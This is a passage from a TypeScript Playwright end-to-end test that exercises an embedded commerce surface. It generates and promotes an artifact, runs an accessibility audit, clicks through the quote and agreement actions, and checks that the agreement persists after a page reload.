    evidence.adminControlledRenderer = {
      rendered: true,
      executedVerb: "inspect_project_lock",
      axeViolations: 0,
    };

    // Embed surface flow
    const genEmbed = await httpJson(
      fixture.base,
      "/api/merchant/commerce/glass/runs",
      fixture.fleetTenant,
      {
        role: "builder",
        modelLockId: fixture.fleetTenant.modelId,
        brandName: "Alpine Fleet Embed",
        directionId: "editorial",
        surface: "embed",
        sandboxDriver: "e2b-compatible",
      },
    );
    assert.equal(genEmbed.status, 200);
    const embedDigest = genEmbed.json.artifact.digest as string;
    const promEmbed = await httpJson(
      fixture.base,
      "/api/merchant/commerce/glass/promote",
      fixture.fleetTenant,
      {
        role: "operator",
        surface: "embed",
        expectedActiveDigest: null,
        candidateDigest: embedDigest,
      },
    );
    assert.equal(promEmbed.status, 200);

    const embedCtx = await browser.newContext({
      viewport: { width: 1280, height: 800 },
    });
    const embedPage = await embedCtx.newPage();
    await embedPage.goto(
      `${fixture.base}/?shop=${fixture.fleetTenant.id}&glassSurface=embed#commerce-flow`,
      {
        waitUntil: "networkidle",
      },
    );
    await dismissPrivacyIfPresent(embedPage);
    await signInShopper(embedPage, fixture.fleetTenant);
    const embedFrame = await getIsolatedFrame(embedPage);
    await embedFrame.locator("#actions-root").waitFor({ state: "visible" });
    await runAxeAudit(embedFrame, fixture.axePath, "embed-surface");
    await embedFrame
      .locator('[data-action-id^="request_quote:"]')
      .first()
      .click();
    await embedFrame.waitForFunction(() => {
      const el = document.querySelector('[data-testid="glass-receipt"]');
      return (
        el && el.textContent && el.textContent.includes("kernel.quote.created")
      );
    });
    await embedFrame
      .locator('[data-action-id="commit_agreement"]')
      .first()
      .click();
    await embedFrame.waitForFunction(() => {
      const el = document.querySelector('[data-testid="glass-receipt"]');
      return (
        el &&
        el.textContent &&
        el.textContent.includes("kernel.agreement.committed")
      );
    });
    const embedAgrId = JSON.parse(
      (await embedFrame
        .locator('[data-testid="glass-receipt"]')
        .textContent()) || "{}",
    ).result?.agreement?.id;
    await embedPage.reload({ waitUntil: "domcontentloaded" });
    await dismissPrivacyIfPresent(embedPage);
    const embedRelBox = embedPage.locator(
      '[data-testid="trusted-reloaded-receipt"]',
    );
    await embedRelBox.waitFor({ state: "visible" });
    const embedReloaded = JSON.parse((await embedRelBox.textContent()) || "{}");
    assert.equal(embedReloaded.reloadedFromServer, true);
    assert.equal(embedReloaded.persistedAgreementId, embedAgrId);
    await embedCtx.close();

    evidence.embedSurface = {
      digest: embedDigest,
      agreementId: embedAgrId,
      reloadedFromServer: true,
      axeViolations: 0,
    };

    if (fixture.summaryOut) {
      fs.writeFileSync(fixture.summaryOut, JSON.stringify(evidence, null, 2));
    }
    console.log("PASS glass.spec.ts:", JSON.stringify(evidence));
  } finally {
    await browser.close();
  }
}

await main();
